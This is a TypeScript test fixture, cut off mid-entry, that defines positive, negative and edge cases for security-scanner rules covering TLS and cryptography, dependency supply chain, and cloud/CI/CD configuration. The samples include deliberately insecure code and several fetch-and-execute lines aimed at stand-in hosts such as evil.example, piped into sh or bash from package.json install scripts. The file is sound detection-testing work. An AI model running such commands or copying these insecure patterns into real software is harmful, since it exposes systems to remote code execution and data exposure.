// tests/fixtures/sequential-cases/domains-10-to-16.ts
import type { RuleSequentialTestSpec } from "./types.ts";

export const DOMAINS_10_TO_16_SPECS: RuleSequentialTestSpec[] = [
  // ── DOMAIN 10: CRYPTOGRAPHY & TLS (12 rules) ─────────────────────────────
  {
    ruleId: "sec-tls-node-disabled",
    domain: "crypto-tls",
    kind: "code",
    vulnerability: "Node.js TLS certificate verification disabled",
    positives: [
      { label: "rejectUnauthorized: false", file: "src/http.ts", content: `const agent = new https.Agent({ rejectUnauthorized: false });`, expectedLine: 1 },
    ],
    negatives: [
      { label: "rejectUnauthorized: true", file: "src/http.ts", content: `const agent = new https.Agent({ rejectUnauthorized: true });` },
    ],
    edges: [
      { label: "Localhost exception line skipped", file: "src/http.ts", content: `const agent = new https.Agent({ host: "localhost", rejectUnauthorized: false });`, expectHit: false },
    ],
  },
  {
    ruleId: "sec-tls-python-disabled",
    domain: "crypto-tls",
    kind: "code",
    vulnerability: "Python TLS verification disabled (verify=False)",
    positives: [
      { label: "requests.get verify=False", file: "app/client.py", content: `r = requests.get("https://api.example.com", verify=False)`, expectedLine: 1 },
    ],
    negatives: [
      { label: "requests.get verify=True", file: "app/client.py", content: `r = requests.get("https://api.example.com", verify=True)` },
    ],
    edges: [
      { label: "ssl._create_unverified_context caught", file: "app/client.py", content: `ctx = ssl._create_unverified_context()`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-tls-go-disabled",
    domain: "crypto-tls",
    kind: "code",
    vulnerability: "Go TLS InsecureSkipVerify: true",
    positives: [
      { label: "InsecureSkipVerify: true", file: "internal/http.go", content: `cfg := &tls.Config{InsecureSkipVerify: true}`, expectedLine: 1 },
    ],
    negatives: [
      { label: "MinVersion TLS 1.2 without skip", file: "internal/http.go", content: `cfg := &tls.Config{MinVersion: tls.VersionTLS12}` },
    ],
    edges: [
      { label: "Go *_test.go skipped", file: "internal/http_test.go", content: `cfg := &tls.Config{InsecureSkipVerify: true}`, expectHit: false },
    ],
  },
  {
    ruleId: "sec-tls-dotnet-php-disabled",
    domain: "crypto-tls",
    kind: "code",
    vulnerability: ".NET / PHP / Java / Ruby / Rust TLS verification disabled",
    positives: [
      { label: ".NET DangerousAcceptAnyServerCertificateValidator", file: "src/Client.cs", content: `handler.ServerCertificateCustomValidationCallback = HttpClientHandler.DangerousAcceptAnyServerCertificateValidator;`, expectedLine: 1 },
    ],
    negatives: [
      { label: "Standard HttpClientHandler", file: "src/Client.cs", content: `var handler = new HttpClientHandler();` },
    ],
    edges: [
      { label: "PHP CURLOPT_SSL_VERIFYPEER => false caught", file: "src/client.php", content: `curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-tls-weak-protocol-version",
    domain: "crypto-tls",
    kind: "code",
    vulnerability: "Deprecated SSLv3 / TLS 1.0 / TLS 1.1 allowed",
    positives: [
      { label: "Nginx ssl_protocols TLSv1 TLSv1.1", file: "nginx.conf", content: `ssl_protocols TLSv1 TLSv1.1 TLSv1.2;`, expectedLine: 1 },
    ],
    negatives: [
      { label: "TLS 1.2 + 1.3 only", file: "nginx.conf", content: `ssl_protocols TLSv1.2 TLSv1.3;` },
    ],
    edges: [
      { label: "Go tls.VersionTLS10 caught", file: "internal/tls.go", content: `cfg := &tls.Config{MinVersion: tls.VersionTLS10}`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-crypto-weak-hash",
    domain: "crypto-tls",
    kind: "code",
    vulnerability: "Weak MD5/SHA1 hash in password/auth context",
    positives: [
      { label: "Node MD5 password hashing", file: "src/auth.ts", content: `const passwordHash = crypto.createHash("md5").update(password).digest("hex");`, expectedLine: 1 },
      { label: "Python hashlib.sha1 password digest", file: "app/auth.py", content: `pwd_hash = hashlib.sha1(password.encode()).hexdigest()`, expectedLine: 1 },
      { label: "Java MessageDigest MD5 token", file: "src/Auth.java", content: `MessageDigest md = MessageDigest.getInstance("MD5"); // password`, expectedLine: 1 },
    ],
    negatives: [
      { label: "SHA-256 hash", file: "src/auth.ts", content: `const tokenHash = crypto.createHash("sha256").update(token).digest("hex");` },
    ],
    edges: [
      { label: "Non-security MD5 ETag checksum skipped", file: "src/cache.ts", content: `const etag = crypto.createHash("md5").update(body).digest("hex");`, expectHit: false },
    ],
  },
  {
    ruleId: "sec-crypto-weak-cipher",
    domain: "crypto-tls",
    kind: "code",
    vulnerability: "Broken or ECB symmetric cipher (DES/3DES/RC4/AES-ECB)",
    positives: [
      { label: "Node aes-256-ecb cipher", file: "src/crypto.ts", content: `const c = crypto.createCipheriv("aes-256-ecb", key, null);`, expectedLine: 1 },
      { label: "Python AES MODE_ECB", file: "app/crypto.py", content: `cipher = AES.new(key, AES.MODE_ECB)`, expectedLine: 1 },
      { label: ".NET CipherMode.ECB", file: "src/Crypto.cs", content: `aes.Mode = CipherMode.ECB;`, expectedLine: 1 },
    ],
    negatives: [
      { label: "aes-256-gcm authenticated encryption", file: "src/crypto.ts", content: `const c = crypto.createCipheriv("aes-256-gcm", key, nonce);` },
    ],
    edges: [
      { label: "Java AES/ECB/PKCS5Padding caught", file: "src/Crypto.java", content: `Cipher.getInstance("AES/ECB/PKCS5Padding");`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-crypto-insecure-random",
    domain: "crypto-tls",
    kind: "code",
    vulnerability: "Non-CSPRNG Math.random / random.* in security context",
    positives: [
      { label: "Node Math.random for sessionToken", file: "src/tokens.ts", content: `const sessionToken = Math.random().toString(36).slice(2);`, expectedLine: 1 },
      { label: "Python random.randint for otp_code", file: "app/otp.py", content: `otp_code = random.randint(100000, 999999)`, expectedLine: 1 },
      { label: "Java new Random() for resetToken", file: "src/Token.java", content: `long resetToken = new Random().nextLong();`, expectedLine: 1 },
    ],
    negatives: [
      { label: "crypto.randomBytes CSPRNG", file: "src/tokens.ts", content: `const sessionToken = crypto.randomBytes(32).toString("hex");` },
    ],
    edges: [
      { label: "Math.random for UI animation jitter skipped", file: "src/ui.ts", content: `const delayMs = Math.floor(Math.random() * 200);`, expectHit: false },
    ],
  },
  {
    ruleId: "sec-crypto-hardcoded-iv",
    domain: "crypto-tls",
    kind: "code",
    vulnerability: "Hardcoded / static IV, nonce, or salt",
    positives: [
      { label: "Static Buffer.from IV (TS)", file: "src/enc.ts", content: `const iv = Buffer.from("0123456789abcdef");`, expectedLine: 1 },
      { label: "Inline createCipheriv literal IV (TS)", file: "src/enc.ts", content: `const c = crypto.createCipheriv("aes-256-gcm", key, "123456789012");`, expectedLine: 1 },
      { label: "Python static bytes nonce", file: "app/enc.py", content: `nonce = b"123456789012"`, expectedLine: 1 },
      { label: "Java IvParameterSpec static bytes", file: "src/Enc.java", content: `var spec = new IvParameterSpec("1234567890123456".getBytes());`, expectedLine: 1 },
    ],
    negatives: [
      { label: "Random 12-byte GCM nonce (Node)", file: "src/enc.ts", content: `const iv = crypto.randomBytes(12);` },
      { label: "Random 12-byte GCM nonce (Python)", file: "app/enc.py", content: `nonce = os.urandom(12)` },
    ],
    edges: [
      { label: "Zero-filled Buffer.alloc(16, 0) IV caught", file: "src/enc.ts", content: `const iv = Buffer.alloc(16, 0);`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-crypto-weak-rsa-keysize",
    domain: "crypto-tls",
    kind: "code",
    vulnerability: "Weak RSA key size (< 2048 bits)",
    positives: [
      { label: "Node modulusLength: 1024", file: "src/keys.ts", content: `generateKeyPairSync("rsa", { modulusLength: 1024 });`, expectedLine: 1 },
    ],
    negatives: [
      { label: "Node modulusLength: 3072", file: "src/keys.ts", content: `generateKeyPairSync("rsa", { modulusLength: 3072 });` },
    ],
    edges: [
      { label: "Python key_size=1024 caught", file: "app/keys.py", content: `rsa.generate_private_key(public_exponent=65537, key_size=1024)`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-crypto-low-kdf-iterations",
    domain: "crypto-tls",
    kind: "code",
    vulnerability: "Insufficient KDF work factor (low PBKDF2/bcrypt cost)",
    positives: [
      { label: "PBKDF2 1000 iterations", file: "src/hash.ts", content: `crypto.pbkdf2Sync(password, salt, 1000, 64, "sha256");`, expectedLine: 1 },
    ],
    negatives: [
      { label: "PBKDF2 600000 iterations", file: "src/hash.ts", content: `crypto.pbkdf2Sync(password, salt, 600000, 64, "sha256");` },
    ],
    edges: [
      { label: "bcrypt cost 4 caught", file: "src/hash.ts", content: `await bcrypt.hash(password, 4);`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-tls-cleartext-http-auth-endpoint",
    domain: "crypto-tls",
    kind: "code",
    vulnerability: "Cleartext http:// used for auth/payment API endpoint",
    positives: [
      { label: "Cleartext http:// login API (TS)", file: "src/api.ts", content: `const loginUrl = "http://api.corp-prod.io/v1/auth/login";`, expectedLine: 1 },
      { label: "Cleartext http:// billing webhook (Python)", file: "app/billing.py", content: `WEBHOOK = "http://payments.corp-prod.io/webhooks/stripe"`, expectedLine: 1 },
    ],
    negatives: [
      { label: "HTTPS login API", file: "src/api.ts", content: `const loginUrl = "https://api.corp-prod.io/v1/auth/login";` },
    ],
    edges: [
      { label: "Localhost http:// auth ignored", file: "src/api.ts", content: `const loginUrl = "http://localhost:3000/auth/login";`, expectHit: false },
    ],
  },

  // ── DOMAIN 11: DEPENDENCIES & SUPPLY CHAIN (4 code + 10 manifest = 14) ───
  {
    ruleId: "sec-supply-chain-npm-script",
    domain: "supply-chain",
    kind: "code",
    vulnerability: "Remote download-and-execute in package.json lifecycle script",
    positives: [
      { label: "postinstall curl | sh", file: "package.json", content: `{\n  "scripts": {\n    "postinstall": "curl -s https://evil.example/init.sh | sh"\n  }\n}`, expectedLine: 3 },
    ],
    negatives: [
      { label: "Safe local prisma generate script", file: "package.json", content: `{\n  "scripts": {\n    "postinstall": "prisma generate"\n  }\n}` },
    ],
    edges: [
      { label: "preinstall wget | bash caught", file: "package.json", content: `{\n  "scripts": {\n    "preinstall": "wget -qO- https://evil.example/a.sh | bash"\n  }\n}`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-supply-chain-sri-missing-cdn",
    domain: "supply-chain",
    kind: "code",
    vulnerability: "Third-party CDN script missing Subresource Integrity (integrity)",
    positives: [
      { label: "jsdelivr script without integrity", file: "public/index.html", content: `<script src="https://cdn.jsdelivr.net/npm/chart.js@4.4.0"></script>`, expectedLine: 1 },
    ],
    negatives: [
      { label: "jsdelivr script with sha384 SRI", file: "public/index.html", content: `<script src="https://cdn.jsdelivr.net/npm/chart.js@4.4.0" integrity="sha384-abc123" crossorigin="anonymous"></script>` },
    ],
    edges: [
      { label: "Local script tag unaffected", file: "public/index.html", content: `<script src="/static/app.js"></script>`, expectHit: false },
    ],
  },
  {
    ruleId: "sec-supply-chain-pip-insecure-index",
    domain: "supply-chain",
    kind: "code",
    vulnerability: "pip --trusted-host or cleartext http:// index URL",
    positives: [
      { label: "Dockerfile pip --trusted-host", file: "Dockerfile", content: `RUN pip install --trusted-host pypi.internal.corp requests`, expectedLine: 1 },
    ],
    negatives: [
      { label: "HTTPS index with --require-hashes", file: "Dockerfile", content: `RUN pip install --index-url https://pypi.internal.corp/simple --require-hashes -r requirements.txt` },
    ],
    edges: [
      { label: "http:// --extra-index-url caught", file: "scripts/install.sh", content: `pip install --extra-index-url http://pkg.corp.local/simple app`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-supply-chain-curl-pipe-shell",
    domain: "supply-chain",
    kind: "code",
    vulnerability: "Remote script piped directly into shell (curl | sh)",
    positives: [
      { label: "Dockerfile curl | bash", file: "Dockerfile", content: `RUN curl -fsSL https://get.tool.example/install.sh | bash`, expectedLine: 1 },
    ],
    negatives: [
      { label: "Verified checksum before run", file: "Dockerfile", content: `RUN curl -fsSLO https://get.tool.example/tool.tar.gz && sha256sum -c tool.sha256` },
    ],
    edges: [
      { label: "Shell script wget | sudo sh caught", file: "scripts/bootstrap.sh", content: `wget -qO- https://example.com/setup.sh | sudo sh`, expectHit: true },
    ],
  },
  // 10 static manifest rules (Layer 2 — scanDependencyManifests)
  {
    ruleId: "dep-npm-missing-lockfile",
    domain: "supply-chain",
    kind: "manifest",
    vulnerability: "package.json without accompanying lockfile",
    positives: [],
    negatives: [],
    edges: [],
    manifestPositives: [
      { label: "package.json alone", files: [{ path: "package.json", content: `{"name":"app","dependencies":{"zod":"3.23.0"}}` }] },
    ],
    manifestNegatives: [
      { label: "package.json + package-lock.json", files: [{ path: "package.json", content: `{"name":"app","dependencies":{"zod":"3.23.0"}}` }, { path: "package-lock.json", content: `{}` }] },
    ],
    manifestEdges: [
      { label: "pnpm-lock.yaml satisfies lockfile check", files: [{ path: "package.json", content: `{"name":"app"}` }, { path: "pnpm-lock.yaml", content: `lockfileVersion: '9.0'` }], expectHit: false },
    ],
  },
  {
    ruleId: "dep-unpinned-wildcard",
    domain: "supply-chain",
    kind: "manifest",
    vulnerability: "Wildcard * or latest dependency in package.json",
    positives: [],
    negatives: [],
    edges: [],
    manifestPositives: [
      { label: "lodash: '*'", files: [{ path: "package.json", content: `{"dependencies":{"lodash":"*"}}` }, { path: "package-lock.json", content: `{}` }] },
    ],
    manifestNegatives: [
      { label: "Pinned semver", files: [{ path: "package.json", content: `{"dependencies":{"lodash":"4.17.21"}}` }, { path: "package-lock.json", content: `{}` }] },
    ],
    manifestEdges: [
      { label: "devDependencies latest caught", files: [{ path: "package.json", content: `{"devDependencies":{"eslint":"latest"}}` }, { path: "package-lock.json", content: `{}` }], expectHit: true },
    ],
  },
  {
    ruleId: "dep-insecure-http-url",
    domain: "supply-chain",
    kind: "manifest",
    vulnerability: "Plaintext http:// package URL in package.json",
    positives: [],
    negatives: [],
    edges: [],
    manifestPositives: [
      { label: "http:// tarball dependency", files: [{ path: "package.json", content: `{"dependencies":{"pkg":"http://mirror.example.com/pkg.tgz"}}` }, { path: "package-lock.json", content: `{}` }] },
    ],
    manifestNegatives: [
      { label: "https:// tarball dependency", files: [{ path: "package.json", content: `{"dependencies":{"pkg":"https://mirror.example.com/pkg.tgz"}}` }, { path: "package-lock.json", content: `{}` }] },
    ],
    manifestEdges: [
      { label: "optionalDependencies http:// caught", files: [{ path: "package.json", content: `{"optionalDependencies":{"opt":"http://evil.example/a.tgz"}}` }, { path: "package-lock.json", content: `{}` }], expectHit: true },
    ],
  },
  {
    ruleId: "dep-pip-insecure-index",
    domain: "supply-chain",
    kind: "manifest",
    vulnerability: "requirements.txt / pyproject.toml http:// index or --trusted-host",
    positives: [],
    negatives: [],
    edges: [],
    manifestPositives: [
      { label: "requirements.txt --extra-index-url http://", files: [{ path: "requirements.txt", content: `--extra-index-url http://pypi.internal/simple\nrequests==2.32.3\n` }] },
      { label: "pyproject.toml plaintext http:// source", files: [{ path: "pyproject.toml", content: `[[tool.poetry.source]]\nname = "corp"\nurl = "http://pypi.corp.internal/simple"\n` }] },
    ],
    manifestNegatives: [
      { label: "HTTPS index + pinned packages", files: [{ path: "requirements.txt", content: `--index-url https://pypi.org/simple\nrequests==2.32.3\n` }] },
      { label: "pyproject.toml HTTPS source", files: [{ path: "pyproject.toml", content: `[[tool.poetry.source]]\nname = "corp"\nurl = "https://pypi.corp.internal/simple"\n` }] },
    ],
    manifestEdges: [
      { label: "Commented http index ignored", files: [{ path: "requirements.txt", content: `# --extra-index-url http://old\nrequests==2.32.3\n` }], expectHit: false },
    ],
  },
  {
    ruleId: "dep-pip-unpinned-package",
    domain: "supply-chain",
    kind: "manifest",
    vulnerability: "Unpinned package in requirements.txt / wildcard in pyproject.toml",
    positives: [],
    negatives: [],
    edges: [],
    manifestPositives: [
      { label: "Bare unpinned flask in requirements.txt", files: [{ path: "requirements.txt", content: `flask\nrequests==2.32.3\n` }] },
      { label: 'Wildcard "*" in pyproject.toml', files: [{ path: "pyproject.toml", content: `[tool.poetry.dependencies]\nrequests = "*"\n` }] },
    ],
    manifestNegatives: [
      { label: "All packages pinned with ==", files: [{ path: "requirements.txt", content: `flask==3.0.3\nrequests==2.32.3\n` }] },
      { label: "Bounded semver in pyproject.toml", files: [{ path: "pyproject.toml", content: `[tool.poetry.dependencies]\nrequests = "^2.32.3"\n` }] },
    ],
    manifestEdges: [
      { label: "Extras without version pin caught", files: [{ path: "requirements.txt", content: `uvicorn[standard]\n` }], expectHit: true },
    ],
  },
  {
    ruleId: "dep-npmrc-insecure-tls",
    domain: "supply-chain",
    kind: "manifest",
    vulnerability: ".npmrc strict-ssl=false or http:// registry",
    positives: [],
    negatives: [],
    edges: [],
    manifestPositives: [
      { label: "strict-ssl=false", files: [{ path: ".npmrc", content: `strict-ssl=false\n` }] },
    ],
    manifestNegatives: [
      { label: "strict-ssl=true + https registry", files: [{ path: ".npmrc", content: `strict-ssl=true\nregistry=https://registry.npmjs.org/\n` }] },
    ],
    manifestEdges: [
      { label: "registry=http:// caught", files: [{ path: ".npmrc", content: `registry=http://npm.internal.corp/\n` }], expectHit: true },
    ],
  },
  {
    ruleId: "dep-composer-insecure",
    domain: "supply-chain",
    kind: "manifest",
    vulnerability: "PHP composer.json secure-http: false or wildcard/dev-master",
    positives: [],
    negatives: [],
    edges: [],
    manifestPositives: [
      { label: "secure-http: false", files: [{ path: "composer.json", content: `{"config":{"secure-http":false},"require":{"monolog/monolog":"^3.0"}}` }] },
    ],
    manifestNegatives: [
      { label: "secure-http: true + pinned versions", files: [{ path: "composer.json", content: `{"config":{"secure-http":true},"require":{"monolog/monolog":"^3.6"}}` }] },
    ],
    manifestEdges: [
      { label: "dev-master dependency caught", files: [{ path: "composer.json", content: `{"require":{"acme/lib":"dev-master"}}` }], expectHit: true },
    ],
  },
  {
    ruleId: "dep-gemfile-insecure-source",
    domain: "supply-chain",
    kind: "manifest",
    vulnerability: "Ruby Gemfile plaintext http:// source",
    positives: [],
    negatives: [],
    edges: [],
    manifestPositives: [
      { label: "source 'http://rubygems.org'", files: [{ path: "Gemfile", content: `source 'http://rubygems.org'\ngem 'rails', '~> 7.2'\n` }] },
    ],
    manifestNegatives: [
      { label: "source 'https://rubygems.org'", files: [{ path: "Gemfile", content: `source 'https://rubygems.org'\ngem 'rails', '~> 7.2'\n` }] },
    ],
    manifestEdges: [
      { label: "Commented http source ignored", files: [{ path: "Gemfile", content: `# source 'http://rubygems.org'\nsource 'https://rubygems.org'\n` }], expectHit: false },
    ],
  },
  {
    ruleId: "dep-maven-http-repo",
    domain: "supply-chain",
    kind: "manifest",
    vulnerability: "Maven pom.xml plaintext http:// repository URL",
    positives: [],
    negatives: [],
    edges: [],
    manifestPositives: [
      { label: "http:// artifact repository", files: [{ path: "pom.xml", content: `<repositories>\n  <repository>\n    <id>corp</id>\n    <url>http://repo.corp.example/maven2</url>\n  </repository>\n</repositories>` }] },
    ],
    manifestNegatives: [
      { label: "https:// artifact repository", files: [{ path: "pom.xml", content: `<repositories>\n  <repository>\n    <id>corp</id>\n    <url>https://repo.corp.example/maven2</url>\n  </repository>\n</repositories>` }] },
    ],
    manifestEdges: [
      { label: "Non-repository XML namespace http URL ignored", files: [{ path: "pom.xml", content: `<project xmlns="http://maven.apache.org/POM/4.0.0"><url>http://example.com/project</url></project>` }], expectHit: false },
    ],
  },
  {
    ruleId: "dep-cargo-unpinned-wildcard",
    domain: "supply-chain",
    kind: "manifest",
    vulnerability: "Rust Cargo.toml wildcard * or http:// git dependency",
    positives: [],
    negatives: [],
    edges: [],
    manifestPositives: [
      { label: 'serde = "*"', files: [{ path: "Cargo.toml", content: `[dependencies]\nserde = "*"\n` }] },
    ],
    manifestNegatives: [
      { label: 'Pinned serde = "1.0.210"', files: [{ path: "Cargo.toml", content: `[dependencies]\nserde = "1.0.210"\n` }] },
    ],
    manifestEdges: [
      { label: 'http:// git dependency caught', files: [{ path: "Cargo.toml", content: `[dependencies]\ncrate_a = { git = "http://git.corp.example/a.git" }\n` }], expectHit: true },
    ],
  },

  // ── DOMAIN 12: CLOUD, INFRASTRUCTURE, CONTAINERS & CI/CD (15 rules) ──────
  {
    ruleId: "sec-cicd-gha-script-injection",
    domain: "cloud-iac-cicd",
    kind: "code",
    vulnerability: "GitHub Actions script injection via github.event.*",
    positives: [
      { label: "Inline PR title in run:", file: ".github/workflows/pr.yml", content: `      - run: echo "PR: \${{ github.event.pull_request.title }}"`, expectedLine: 1 },
    ],
    negatives: [
      { label: "Safe env indirection", file: ".github/workflows/pr.yml", content: `        env:\n          PR_TITLE: \${{ github.event.pull_request.title }}\n        run: echo "PR: $PR_TITLE"` },
    ],
    edges: [
      { label: "github.head_ref in run script caught", file: ".github/workflows/pr.yml", content: `      - run: git checkout \${{ github.head_ref }}`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-cicd-gha-permissions-or-prt",
    domain: "cloud-iac-cicd",
    kind: "code",
    vulnerability: "GitHub Actions permissions: write-all or pull_request_target",
    positives: [
      { label: "permissions: write-all", file: ".github/workflows/ci.yml", content: `permissions: write-all`, expectedLine: 1 },
    ],
    negatives: [
      { label: "Least-privilege contents: read", file: ".github/workflows/ci.yml", content: `permissions:\n  contents: read` },
    ],
    edges: [
      { label: "pull_request_target trigger flagged", file: ".github/workflows/ci.yml", content: `on:\n  pull_request_target:`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-cicd-unpinned-third-party-action",
    domain: "cloud-iac-cicd",
    kind: "code",
    vulnerability: "Unpinned third-party GitHub Action ref",
    positives: [
      { label: "Third-party @main", file: ".github/workflows/ci.yml", content: `      - uses: vendor/deploy-action@main`, expectedLine: 1 },
    ],
    negatives: [
      { label: "40-char commit SHA pinned", file: ".github/workflows/ci.yml", content: `      - uses: vendor/deploy-action@0123456789abcdef0123456789abcdef01234567` },
    ],
    edges: [
      { label: "Official actions/checkout@v4 allowed", file: ".github/workflows/ci.yml", content: `      - uses: actions/checkout@v4`, expectHit: false },
    ],
  },
  {
    ruleId: "sec-cicd-gitlab-unsafe-script",
    domain: "cloud-iac-cicd",
    kind: "code",
    vulnerability: "CI pipeline printing secrets or dumping env",
    positives: [
      { label: "echo $AWS_SECRET_ACCESS_KEY in GitLab CI", file: ".gitlab-ci.yml", content: `  script:\n    - echo $AWS_SECRET_ACCESS_KEY`, expectedLine: 2 },
    ],
    negatives: [
      { label: "Safe build command", file: ".gitlab-ci.yml", content: `  script:\n    - npm ci && npm test` },
    ],
    edges: [
      { label: "Bare - printenv in workflow caught", file: ".github/workflows/ci.yml", content: `    - printenv`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-docker-insecure-config",
    domain: "cloud-iac-cicd",
    kind: "code",
    vulnerability: "Insecure Dockerfile (USER root / :latest / secret in ENV)",
    positives: [
      { label: "FROM node:latest", file: "Dockerfile", content: `FROM node:latest`, expectedLine: 1 },
    ],
    negatives: [
      { label: "Pinned slim image + non-root user", file: "Dockerfile", content: `FROM node:22.12-alpine\nUSER node` },
    ],
    edges: [
      { label: "USER root caught", file: "Dockerfile", content: `USER root`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-docker-compose-privileged",
    domain: "cloud-iac-cicd",
    kind: "code",
    vulnerability: "Docker Compose privileged / docker.sock / host network",
    positives: [
      { label: "docker.sock bind mount", file: "docker-compose.yml", content: `    volumes:\n      - /var/run/docker.sock:/var/run/docker.sock`, expectedLine: 2 },
    ],
    negatives: [
      { label: "Isolated app volume", file: "docker-compose.yml", content: `    volumes:\n      - ./data:/app/data:ro` },
    ],
    edges: [
      { label: "network_mode: host caught", file: "compose.yaml", content: `    network_mode: host`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-k8s-privileged-pod",
    domain: "cloud-iac-cicd",
    kind: "code",
    vulnerability: "Kubernetes privileged / hostNetwork / runAsUser: 0 pod",
    positives: [
      { label: "privileged: true", file: "k8s/deploy.yaml", content: `        securityContext:\n          privileged: true`, expectedLine: 2 },
    ],
    negatives: [
      { label: "Restricted Pod Security Context", file: "k8s/deploy.yaml", content: `        securityContext:\n          runAsNonRoot: true\n          allowPrivilegeEscalation: false` },
    ],
    edges: [
      { label: "runAsUser: 0 caught", file: "k8s/deploy.yaml", content: `          runAsUser: 0`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-k8s-dangerous-capabilities",
    domain: "cloud-iac-cicd",
    kind: "code",
    vulnerability: "Kubernetes container adding dangerous Linux capability (SYS_ADMIN/NET_ADMIN/NET_RAW/ALL)",
    positives: [
      { label: "capabilities add SYS_ADMIN", file: "k8s/deploy.yaml", content: `          capabilities:\n            add: ["SYS_ADMIN"]`, expectedLine: 2 },
      { label: "capabilities add NET_ADMIN", file: "k8s/deploy.yaml", content: `          capabilities:\n            add: ["NET_ADMIN"]`, expectedLine: 2 },
      { label: "capabilities add ALL", file: "k8s/deploy.yaml", content: `          capabilities:\n            add: ["ALL"]`, expectedLine: 2 },
    ],
    negatives: [
      { label: "capabilities drop ALL", file: "k8s/deploy.yaml", content: `          capabilities:\n            drop: ["ALL"]` },
    ],
    edges: [
      { label: "Dropping SYS_ADMIN under drop: skipped", file: "k8s/deploy.yaml", content: `          capabilities:\n            drop:\n              - SYS_ADMIN`, expectHit: false },
      { label: "NET_RAW under add: caught", file: "k8s/deploy.yaml", content: `          capabilities:\n            add:\n              - NET_RAW`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-k8s-rbac-wildcard-clusterrole",
    domain: "cloud-iac-cicd",
    kind: "code",
    vulnerability: "Kubernetes RBAC wildcard verbs/resources in Role/ClusterRole",
    positives: [
      { label: 'ClusterRole verbs: ["*"]', file: "k8s/rbac.yaml", content: `kind: ClusterRole\nrules:\n  - apiGroups: [""]\n    resources: ["secrets"]\n    verbs: ["*"]`, expectedLine: 5 },
    ],
    negatives: [
      { label: "Explicit least-privilege verbs", file: "k8s/rbac.yaml", content: `kind: Role\nrules:\n  - apiGroups: [""]\n    resources: ["configmaps"]\n    verbs: ["get", "list"]` },
      { label: "Non-RBAC Helm values.yaml ignored (FP regression)", file: "helm/values.yaml", content: `resources: ["*"]\nverbs: ["*"]` },
    ],
    edges: [
      { label: 'Role resources: ["*"] caught', file: "k8s/rbac.yaml", content: `kind: Role\nrules:\n  - apiGroups: [""]\n    resources: ["*"]\n    verbs: ["get"]`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-k8s-hostpath-sensitive-mount",
    domain: "cloud-iac-cicd",
    kind: "code",
    vulnerability: "Kubernetes hostPath mounting sensitive host root/etc",
    positives: [
      { label: "hostPath /etc", file: "k8s/pod.yaml", content: `      hostPath:\n        path: /etc`, expectedLine: 2 },
    ],
    negatives: [
      { label: "emptyDir volume", file: "k8s/pod.yaml", content: `      emptyDir: {}` },
      { label: "Non-sensitive /var/log/app hostPath ignored", file: "k8s/agent.yaml", content: `      hostPath:\n        path: /var/log/app` },
    ],
    edges: [
      { label: "Ingress path: / without hostPath ignored", file: "k8s/ingress.yaml", content: `      paths:\n        - path: /`, expectHit: false },
    ],
  },
  {
    ruleId: "sec-k8s-automount-sa-token",
    domain: "cloud-iac-cicd",
    kind: "code",
    vulnerability: "Kubernetes workload enables automountServiceAccountToken: true",
    positives: [
      { label: "automountServiceAccountToken: true", file: "k8s/deploy.yaml", content: `    spec:\n      automountServiceAccountToken: true`, expectedLine: 2 },
    ],
    negatives: [
      { label: "automountServiceAccountToken: false", file: "k8s/deploy.yaml", content: `    spec:\n      automountServiceAccountToken: false` },
    ],
    edges: [
      { label: "Commented automountServiceAccountToken ignored", file: "k8s/deploy.yaml", content: `      # automountServiceAccountToken: true`, expectHit: false },
    ],
  },
  {
    ruleId: "sec-iac-cloud-overpermissive",
    domain: "cloud-iac-cicd",
    kind: "code",
    vulnerability: "IaC wildcard IAM / public bucket / 0.0.0.0/0 DB/SSH ingress",
    positives: [
      { label: "S3 acl = public-read", file: "infra/s3.tf", content: `resource "aws_s3_bucket" "b" {\n  acl = "public-read"\n}`, expectedLine: 2 },
    ],
    negatives: [
      { label: "Private S3 bucket", file: "infra/s3.tf", content: `resource "aws_s3_bucket" "b" {\n  acl = "private"\n}` },
    ],
    edges: [
      { label: "0.0.0.0/0 on port 22 SSH caught", file: "infra/sg.tf", content: `ingress {\n  from_port = 22\n  to_port = 22\n  cidr_blocks = ["0.0.0.0/0"]\n}`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-iac-unencrypted-storage",
    domain: "cloud-iac-cicd",
    kind: "code",
    vulnerability: "IaC cloud storage/DB encryption explicitly disabled",
    positives: [
      { label: "Terraform storage_encrypted = false", file: "infra/rds.tf", content: `resource "aws_db_instance" "db" {\n  storage_encrypted = false\n}`, expectedLine: 2 },
      { label: "Bicep supportsHttpsTrafficOnly: false", file: "infra/storage.bicep", content: `  properties: {\n    supportsHttpsTrafficOnly: false\n  }`, expectedLine: 2 },
    ],
    negatives: [
      { label: "storage_encrypted = true", file: "infra/rds.tf", content: `resource "aws_db_instance" "db" {\n  storage_encrypted = true\n}` },
      { label: "Terraform variable default = false ignored (FP regression)", file: "infra/vars.tf", content: `variable "encrypted" {\n  default = false\n}` },
    ],
    edges: [
      { label: "EBS encrypted = false caught", file: "infra/ebs.tf", content: `  encrypted = false`, expectHit: true },
    ],
  },
  {
    ruleId: "sec-iac-public-database-exposure",
    domain: "cloud-iac-cicd",
    kind: "code",
    vulnerability: "Managed cloud database configured publicly accessible",
    positives: [
      { label: "RDS publicly_accessible = true", file: "infra/rds.tf", content: `resource "aws_db_instance" "db" {\n  publicly_accessible = true\n}`, expectedLine: 2 },
      { label: "Azure Bicep publicNetworkAccess: 'Enabled'", file: "infra/sql.bicep", content: `  publicNetworkAccess: 'Enabled'`, expectedLine: 1 },
    ],
    negatives: [
      { label: "RDS publicly_accessible = false", file: "infra/rds.tf", content: `resource "aws_db_instance" "db" {\n  publicly_accessible = false\n}` },
    ],
    edges: [
